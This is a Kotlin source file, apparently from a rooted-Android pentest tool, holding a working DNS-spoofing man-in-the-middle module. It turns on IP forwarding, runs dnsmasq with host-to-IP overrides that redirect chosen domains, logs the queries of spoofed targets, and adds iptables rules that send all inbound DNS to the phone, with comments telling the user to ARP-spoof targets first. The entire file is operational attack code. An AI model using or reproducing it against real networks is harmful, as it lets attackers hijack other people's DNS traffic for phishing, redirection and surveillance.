package com.cvehunter.root

/**
 * DNS spoofing / MITM:
 *  1. ARP-spoof the target(s) first so their DNS reaches this phone,
 *  2. start dnsmasq bound to :53,
 *  3. (optional) iptables DNAT any DNS that does reach the box onto dnsmasq.
 * HTTPS content is NOT decrypted.
 */
object RootMitm {

    private const val LOG = "/data/local/tmp/cvehunter-dnsmasq.log"

    fun localIp(): String? =
        RootShell.exec("ip -4 addr show ${RootExploits.wifiIface()} | awk '/inet /{print \$2}' | cut -d/ -f1", 5)
            .lineSequence().firstOrNull { it.contains('.') }?.trim()

    /**
     * @param overrides host->IP mappings, e.g. "example.com" to "10.0.0.5"
     */
    fun start(dnsServer: String = "1.1.1.1", overrides: Map<String, String> = emptyMap()): String {
        RootShell.exec("echo 1 > /proc/sys/net/ipv4/ip_forward", 5)
        RootShell.exec("pkill dnsmasq 2>/dev/null; pkill -f 'dnsmasq.*--port=53' 2>/dev/null", 5)
        val addrArgs = overrides.entries.joinToString(" ") { (host, ip) -> "--address=/$host/$ip" }
        val dm = ToolBox.cmd("dnsmasq") ?: "dnsmasq"
        val out = RootShell.exec(
            "nohup $dm --port=53 --no-resolv --server=$dnsServer " +
                "--listen-address=0.0.0.0 $addrArgs --log-queries > $LOG 2>&1 & " +
                "sleep 1; pgrep -af dnsmasq",
            10)
        return if (out.contains("dnsmasq"))
            "DNS MITM up on :53 (upstream $dnsServer, ${overrides.size} overrides). " +
                "ARP-spoof targets, then watch $LOG"
        else "dnsmasq failed: ${out.trim()}"
    }

    /** DNAT every DNS packet that arrives at this phone to dnsmasq (useful post-ARP-spoof). */
    fun redirectInboundDns(): String {
        val ip = localIp() ?: return "No local IP"
        return RootShell.exec(
            "iptables -t nat -A PREROUTING -p udp --dport 53 -j DNAT --to-destination $ip:53; " +
                "iptables -t nat -A PREROUTING -p tcp --dport 53 -j DNAT --to-destination $ip:53; " +
                "iptables -t nat -L PREROUTING -n | tail -3",
            10)
    }

    fun tailLog(lines: Int = 30): String = RootShell.exec("tail -n $lines $LOG 2>/dev/null", 5)

    fun stop() = RootShell.exec(
        "pkill dnsmasq; iptables -t nat -F; echo 0 > /proc/sys/net/ipv4/ip_forward", 5)
}
